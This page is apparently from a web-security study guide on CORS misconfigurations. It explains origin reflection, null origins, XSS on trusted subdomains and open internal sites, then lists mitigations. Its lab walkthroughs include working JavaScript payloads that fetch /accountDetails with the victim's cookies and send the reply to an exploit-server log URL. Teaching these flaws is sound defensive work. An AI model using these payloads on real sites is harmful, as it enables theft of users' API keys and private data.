[Home](../README.md) / [All topics](README.md) / Browser attacks

# Cross-origin resource sharing (CORS)

> **In plain words:** Rules that decide which other websites may read a site's data.

**On this page:** [What it is](#what-it-is) · [Quick test list](#quick-test-list) · [Common mistakes](#common-mistakes) · [Mitigation](#mitigation)

## What it is

- The **same-origin policy** lets a site send requests to another site but normally stops it from reading the reply.
- **CORS** relaxes this rule in a controlled way, using response headers.
- If CORS is set up badly, a malicious site can read private data.

CORS does not protect against [CSRF](23-csrf.md).

| Header | Meaning |
|---|---|
| `Origin` (request) | The site making the request |
| `Access-Control-Allow-Origin` | The site allowed to read the reply |
| `Access-Control-Allow-Credentials: true` | Cookies may be included |

## Quick test list

Change the `Origin` header to each of these and check whether the reply allows it:

1. Any random site
2. `null`
3. A name that **starts** with the site's domain
4. A name that **ends** with the site's domain

## Common mistakes

### 1. Any origin is accepted

The server copies the `Origin` header into its reply:

```http
GET /sensitive-victim-data HTTP/1.1
Host: vulnerable-website.com
Origin: https://malicious-website.com
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://malicious-website.com
Access-Control-Allow-Credentials: true
```

**Lab: basic origin reflection**

1. Log in and find the `/accountDetails` request.
2. Add an `Origin` header with any domain. The reply allows it.
3. Put this on the exploit server and deliver it. The victim's API key appears in the log:

```html
<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
req.withCredentials = true;
req.send();
function reqListener() {
  location='/log?key='+this.responseText;
}
</script>
```

### 2. The `null` origin is allowed

Some sites allow `Origin: null`. A sandboxed iframe can send this value, so an attacker can use it.

### 3. A trusted site has XSS

If the site trusts a subdomain that has an XSS flaw, the attacker can use that subdomain to read data:

```text
https://subdomain.vulnerable-website.com/?xss=<script>cors-stuff-here</script>
```

#### Trusting an HTTP subdomain

If the trusted subdomain uses plain HTTP, someone who can intercept the victim's traffic can abuse it:

1. The victim makes a plain HTTP request.
2. The attacker redirects it to `http://trusted-subdomain.vulnerable-website.com`.
3. The attacker intercepts that request and returns a page with a CORS request.
4. The browser sends the request to the main site from the trusted origin.
5. The site returns the private data, and the attacker's page reads it.

**Lab steps**

1. Log in and find `/accountDetails`. The `Access-Control-Allow-Credentials` header shows that CORS is supported.
2. Send an `Origin` that ends with the lab's domain, such as `http://stock.YOUR-LAB-ID.web-security-academy.net`. The reply copies it into `Access-Control-Allow-Origin`.
3. Click **Check stock**. It opens an HTTP subdomain. Test `productId=<script>alert(1)</script>`. It has XSS.
4. Combine both flaws on the exploit server:

```html
<script>
document.location="http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true; req.send(); function reqListener() {location='https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1"
</script>
```

5. The administrator's API key appears in the log.

### 4. Internal sites without login

Without `Access-Control-Allow-Credentials: true`, cookies are not sent, so an attacker usually gets only public content. Internal sites are the exception:

```http
GET /reader?url=doc1.pdf
Host: intranet.normal-website.com
Origin: https://normal-website.com
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
```

An employee who visits a malicious site can become a bridge into the internal network.

## Mitigation

- **Allow only trusted sites.** Never copy the `Origin` header without checking it.
- **Do not allow `null`.**
- **Avoid `*` on internal networks.**
- **Protect the server too.** CORS only guides browsers, so keep authentication and session checks in place.

---

Previous: [Clickjacking](24-clickjacking.md) | Next: [Prototype pollution](26-prototype-pollution.md)
